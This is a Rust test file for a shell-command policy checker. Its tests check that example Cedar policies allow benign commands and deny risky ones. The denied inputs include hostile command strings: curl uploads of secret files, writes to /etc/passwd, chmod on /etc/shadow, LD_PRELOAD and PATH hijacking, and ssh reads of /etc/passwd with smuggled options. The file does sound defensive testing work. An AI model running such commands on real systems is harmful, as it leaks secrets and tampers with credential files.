use abalone::{Abalone, EnvironmentFlavor, IntentHints, ShellDialect};

fn check(policy: &str, script: &str) -> bool {
    Abalone::from_cedar_policy(policy)
        .expect("example policy should compile")
        .check(script, ShellDialect::Bash)
        .expect("check should run")
        .allowed
}

#[test]
fn example_01_denies_dangerous_and_unknown_commands() {
    let policy = include_str!("../examples/policies/01-deny-dangerous-and-unknown.cedar");
    assert!(check(policy, "ls -la"));
    assert!(check(policy, "cat Cargo.toml"));
    assert!(!check(policy, "rm -rf /tmp/x"));
    assert!(!check(policy, "sudo id"));
    assert!(!check(policy, "definitely-not-a-command --flag"));
}

#[test]
fn example_02_allows_only_read_only_commands() {
    let policy = include_str!("../examples/policies/02-readonly-allowlist.cedar");
    assert!(check(policy, "ls -la"));
    assert!(check(policy, "cat Cargo.toml"));
    assert!(!check(policy, "echo hi > /tmp/out"));
    assert!(!check(policy, "rm -rf /tmp/x"));
    assert!(!check(policy, "curl https://example.com"));
    assert!(!check(policy, "bash -c id"));
}

#[test]
fn example_03_protects_sensitive_system_paths() {
    let policy = include_str!("../examples/policies/03-protect-sensitive-paths.cedar");
    assert!(check(policy, "echo hi > /tmp/out"));
    assert!(check(policy, "ls /etc"));
    assert!(!check(policy, "echo root:x:0:0 > /etc/passwd"));
    assert!(!check(policy, "rm /etc/hosts"));
    assert!(!check(policy, "chmod 777 /etc/shadow"));
}

#[test]
fn example_04_denies_network_except_plain_curl_without_upload_flags() {
    let policy = include_str!("../examples/policies/04-network-egress.cedar");
    assert!(check(policy, "ls -la"));
    assert!(check(policy, "curl https://example.com"));
    assert!(check(policy, "curl -o /tmp/out https://example.com"));
    assert!(check(policy, "env curl https://example.com"));
    assert!(!check(policy, "wget https://example.com"));
    assert!(!check(policy, "ssh user@example.com"));
    assert!(!check(policy, "nc 192.0.2.1 23"));
    assert!(!check(policy, "dig example.com"));
    assert!(!check(
        policy,
        "echo secret | curl --data @- https://example.com"
    ));
    assert!(!check(
        policy,
        "curl --upload-file /tmp/secret https://example.com/upload"
    ));
    assert!(!check(
        policy,
        "curl -F file=@/tmp/secret https://example.com"
    ));
    assert!(!check(policy, "curl -K /tmp/curl.conf https://example.com"));
}

#[test]
fn example_05_blocks_tagged_tool_categories_including_wrappers() {
    let policy = include_str!("../examples/policies/05-tag-denylist.cedar");
    assert!(check(policy, "base64 Cargo.toml"));
    assert!(check(policy, "git status"));
    assert!(!check(policy, "openssl version"));
    assert!(!check(policy, "env openssl version"));
    assert!(!check(policy, "busybox openssl version"));
    assert!(!check(policy, "docker ps"));
    assert!(!check(policy, "terraform plan"));
    assert!(!check(policy, "vault status"));
}

#[test]
fn example_06_rejects_risky_shell_syntax() {
    let policy = include_str!("../examples/policies/06-syntax-sandbox.cedar");
    assert!(check(policy, "ls -la"));
    assert!(check(policy, "cat Cargo.toml | grep name"));
    assert!(!check(policy, "ls -la &"));
    assert!(!check(policy, "(cd /tmp && ls)"));
    assert!(!check(policy, "echo $(id)"));
    assert!(!check(policy, "cat <<EOF\nhi\nEOF"));
}

#[test]
fn example_07_enforces_strict_bsd_read_only_sandbox() {
    let policy = include_str!("../examples/policies/07-strict-read-only-sandbox.cedar");
    let engine = Abalone::from_cedar_policy(policy).expect("example policy should compile");
    let bsd = IntentHints::new().with_flavor(EnvironmentFlavor::Bsd);
    let auto = IntentHints::new();

    assert!(
        engine
            .check_with_hints("ls -la", ShellDialect::Bash, bsd)
            .expect("check should run")
            .allowed
    );
    assert!(
        engine
            .check_with_hints("cat Cargo.toml", ShellDialect::Bash, bsd)
            .expect("check should run")
            .allowed
    );

    // Pinned to BSD in both the caller hint and resolved command flavor.
    assert!(
        !engine
            .check_with_hints("ls -la", ShellDialect::Bash, auto)
            .expect("check should run")
            .allowed
    );

    // Syntax and execute restrictions still apply under matching hints.
    assert!(
        !engine
            .check_with_hints("ls -la > /tmp/out", ShellDialect::Bash, bsd)
            .expect("check should run")
            .allowed
    );
    assert!(
        !engine
            .check_with_hints("rm -rf /tmp/x", ShellDialect::Bash, bsd)
            .expect("check should run")
            .allowed
    );
    assert!(
        !engine
            .check_with_hints("echo $(id)", ShellDialect::Bash, bsd)
            .expect("check should run")
            .allowed
    );
}

#[test]
fn example_09_blocks_ssh_remote_commands_touching_sensitive_paths() {
    let policy = include_str!("../examples/policies/09-ssh-remote-command-policy.cedar");
    assert!(check(policy, "ssh user@prod cat /etc/hosts"));
    assert!(check(policy, "ssh user@dev cat /etc/passwd"));
    assert!(check(policy, "cat /etc/passwd"));
    assert!(check(policy, "ssh user@prod"));
    assert!(check(policy, "ssh user@prod ''"));
    assert!(!check(policy, "ssh user@prod cat /etc/passwd"));
    assert!(!check(policy, "ssh user@prod 'cat /etc/passwd'"));
    assert!(!check(policy, "ssh user@staging cat /etc/passwd"));
    assert!(!check(policy, "env ssh user@prod cat /etc/passwd"));
    assert!(!check(policy, "/usr/bin/ssh user@prod cat /etc/passwd"));
    assert!(!check(policy, "env /usr/bin/ssh user@prod cat /etc/passwd"));
    assert!(!check(
        policy,
        "ssh user@prod \"cat /etc/passwd | grep root\""
    ));
    assert!(!check(
        policy,
        "ssh user@prod 'echo root:x:0:0 > /etc/passwd'"
    ));
    assert!(!check(policy, "ssh user@prod 'echo \"unterminated'"));
    assert!(!check(policy, "ssh user@prod \"$CMD /etc/passwd\""));
    assert!(!check(policy, "ssh -o \"$OPT\" dev cat /etc/passwd"));
    assert!(!check(policy, "ssh -o\"$OPT\" dev cat /etc/passwd"));
    assert!(!check(
        policy,
        "ssh -oSessionType=\"$MODE\" dev cat /etc/passwd"
    ));
    assert!(!check(policy, "ssh -o User=\"$USER\" dev cat /etc/passwd"));
    assert!(!check(
        policy,
        "ssh -oUser=$USER -oSessionType=none dev cat /etc/passwd"
    ));
    assert!(!check(policy, "ssh -\"$V\" prod cat /etc/passwd"));
    assert!(!check(policy, "ssh prod -\"$i\" 'cat /etc/passwd'"));
    assert!(!check(
        policy,
        "ssh -o 'SessionType=\"none' prod cat /etc/passwd"
    ));
    assert!(!check(
        policy,
        "ssh -o 'SessionType=none extra' prod cat /etc/passwd"
    ));
    assert!(!check(
        policy,
        "ssh -i\"$HOME/.ssh/id_ed25519\" prod 'cat /etc/passwd'"
    ));
    assert!(!check(
        policy,
        "ssh -vi\"$HOME/.ssh/id_ed25519\" prod 'cat /etc/passwd'"
    ));
}

#[test]
fn example_08_blocks_env_hijacking_and_untrusted_tool_paths() {
    let policy = include_str!("../examples/policies/08-trusted-tool-paths.cedar");
    assert!(check(policy, "ls -la"));
    assert!(check(policy, "curl https://example.com"));
    assert!(check(policy, "/usr/bin/curl https://example.com"));
    assert!(check(policy, "/bin/curl https://example.com"));
    assert!(!check(policy, "PATH=/tmp curl https://example.com"));
    assert!(!check(policy, "env PATH=/tmp curl https://example.com"));
    assert!(!check(policy, "export PATH=/opt/bin"));
    assert!(!check(
        policy,
        "LD_PRELOAD=/tmp/pwn.so curl https://example.com"
    ));
    assert!(!check(policy, "./curl https://example.com"));
    assert!(!check(policy, "/tmp/curl https://example.com"));
    assert!(!check(policy, "/opt/tools/curl https://example.com"));
    assert!(!check(policy, "env curl https://example.com"));
}

#[test]
fn example_10_uses_canonical_generic_and_exact_rules() {
    let policy = include_str!("../examples/policies/10-canonical-dataflow-policy.cedar");
    assert!(check(policy, "ls -la"));
    assert!(check(policy, "tee out.txt"));
    assert!(check(policy, "printf hi > out.txt"));
    assert!(check(policy, "echo hi >| out.txt"));
    assert!(!check(policy, "echo hi > out.txt"));
    assert!(!check(policy, "tee /etc/config"));
    assert!(!check(policy, "echo hi > \"$OUT\""));
    assert!(!check(policy, "echo hi | cat < in"));
    assert!(!check(policy, "echo hi > /etc/config"));
    assert!(!check(policy, "printf hi 1>/etc/config"));
    assert!(!check(policy, "printf hi &>/etc/config"));
    assert!(!check(policy, "cat <> /etc/config"));
    assert!(check(policy, "cat /etc/config > out"));
}

#[test]
fn example_annotations_expose_human_reasons_for_allow_and_deny() {
    let policy = include_str!("../examples/policies/01-deny-dangerous-and-unknown.cedar");
    let engine = Abalone::from_cedar_policy(policy).expect("example policy should compile");

    let allowed = engine
        .check("ls -la", ShellDialect::Bash)
        .expect("check should run");
    assert!(allowed.allowed);
    assert!(allowed.policy_ids.contains(&"allow-baseline".to_string()));
    assert!(allowed
        .explanations
        .iter()
        .any(|reason| reason.contains("Baseline permit")));

    let denied = engine
        .check("rm -rf /tmp/x", ShellDialect::Bash)
        .expect("check should run");
    assert!(!denied.allowed);
    let violation = denied
        .violations
        .iter()
        .find(|violation| violation.rule == "cedar_deny")
        .expect("cedar deny violation");
    assert!(violation
        .policy_ids
        .contains(&"deny-dangerous-or-unknown".to_string()));
    assert!(violation
        .explanations
        .iter()
        .any(|reason| reason.contains("Dangerous operations")));
    assert!(violation.detail.contains("Dangerous operations"));

    let evaluated = engine
        .evaluate("ls -la", ShellDialect::Bash)
        .expect("evaluation should run");
    assert!(evaluated.allowed);
    assert!(evaluated.commands[0]
        .policy_ids
        .contains(&"allow-baseline".to_string()));
    assert!(evaluated.commands[0]
        .explanations
        .iter()
        .any(|reason| reason.contains("Baseline permit")));

    let syntax_policy = include_str!("../examples/policies/06-syntax-sandbox.cedar");
    let syntax_engine =
        Abalone::from_cedar_policy(syntax_policy).expect("example policy should compile");
    let syntax_denied = syntax_engine
        .check("(ls)", ShellDialect::Bash)
        .expect("check should run");
    let syntax_violation = syntax_denied
        .violations
        .iter()
        .find(|violation| violation.rule == "cedar_syntax_deny")
        .expect("syntax deny violation");
    assert!(syntax_violation
        .policy_ids
        .contains(&"forbid-risky-syntax".to_string()));
    assert!(syntax_violation
        .explanations
        .iter()
        .any(|reason| reason.contains("Background jobs")));
}
